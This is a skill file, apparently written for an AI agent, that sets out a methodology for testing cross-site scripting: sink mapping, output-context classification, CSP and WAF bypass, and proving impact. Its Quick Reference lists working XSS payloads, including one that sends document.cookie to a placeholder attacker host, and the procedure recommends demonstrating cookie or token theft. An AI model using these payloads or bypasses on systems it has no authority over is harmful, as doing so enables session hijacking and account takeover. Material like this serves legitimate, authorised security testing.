---
name: xss
description: "Test XSS: contexts, sinks, CSP and WAF bypasses."
version: 0.1.0
author: SnailSploit / Kai Aizen (original), Hermes Agent (rework)
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    upstream: https://github.com/SnailSploit/claude-red
    tags: [xss, dom, csp, mutation, web]
    related_skills: [sqli-testing, ssrf]
---

# Cross-Site Scripting

Find reflected, stored, DOM and mutation XSS, match the payload to the exact output context,
and route around CSP and filters. Context tables, sinks and bypasses are in `references/`.

## When to Use

- Any reflected parameter, stored field, or client-side sink (`innerHTML`,
  `document.write`, `eval`, framework escape hatches).
- A file upload that accepts `.html`, `.svg` or `.xml` and serves it with a browser content
  type, which is stored XSS without a database.
- A CSP or WAF that blocks the obvious payload.
- A DOM XSS hunt in a SPA.

Don't use for cases with no rendered output and no DOM sink, or for SSTI where the payload
runs server-side.

## Prerequisites

- A browser with devtools (DOM sink tracing under Sources, breakpoints on `innerHTML`).
- A way to see reflected output unencoded: proxy, `view-source`, or the raw response.
- The CSP header, so bypass work targets the actual policy.

## Procedure

1. Map the reflection points and the DOM sinks. Grep the JS bundle for
   `innerHTML|outerHTML|insertAdjacentHTML|document.write|eval|srcdoc|location.hash`.
   Criterion: sink list with source-to-sink path per candidate.
2. Classify the context at each sink: HTML body, attribute (quoted, unquoted), URL, script
   string, JSON, template expression. Criterion: context recorded per sink.
3. Send a context-correct canary; use a distinctive string that also reports where it lands.
   Criterion: canary observed unencoded in the response or in the DOM.
4. Build the smallest executing payload for that context and confirm execution with a
   callback or an obvious DOM change. Criterion: callback or DOM proof.
5. If CSP blocks it, enumerate the policy: nonce, hash, `strict-dynamic`, allowlisted hosts,
   `unsafe-inline`. Then pick a bypass or a non-execution route.
   Criterion: policy parsed and one bypass or alternate impact chosen.
6. Prove impact beyond `alert`: cookie or token theft, CSRF token read, admin action, or
   session pivot. Criterion: one impact demonstrated.

## Quick Reference

```
"><img src=x onerror=confirm(document.domain)>
' onfocus='confirm(1)' autofocus='
javascript:confirm(1)
</script><img src=x onerror=confirm(1)>
<img src=x onerror="fetch('//attacker.tld/'+document.cookie)">
<svg/onload=confirm(1)>
```

## Pitfalls

- The canary must be context-correct or the "no execution" conclusion is wrong.
- Framework interpolation escapes by default; the bug is in a raw-HTML helper
  (`dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`), not in `{{ }}`.
- Attributes without quotes split the payload; a space is a new attribute.
- `javascript:` in `href` is blocked when the app allows a URL allowlist; check `srcset` and
  `formaction` too.
- CSP `report-only` blocks nothing. Read the header name, not just the value.
- Mutation XSS fires after the sanitizer round-trip; test the sanitized output, not the input.
- HttpOnly cookies are not readable; use a fetch to an authenticated endpoint instead.

## Verification

- The callback lands with the victim context's `document.domain` or cookies in the path.
- Execution reproduces in a fresh browser profile with no extensions.
- For stored XSS, the payload fires for a second user, not only the sender.
- `curl` does not run JavaScript, so an uploaded or stored payload is unproven until a browser
  fetches it: `firefox --headless --screenshot /tmp/x.png <url>` with a listener on the
  callback port is enough.

## References

_Read only the references the current step needs, one or two at a time._

| File | Topic |
|---|---|
| `references/06-mechanisms.md` | Contexts and sinks |
| `references/07-hunt.md` | Finding sinks |
| `references/08-bypass-techniques.md` | Filters |
| `references/09-vulnerabilities.md` | CSP, mXSS, DOM clobbering |
| `references/10-methodologies.md` | Payload construction |
| `references/11-remediation-recommendations.md` | Fixes |
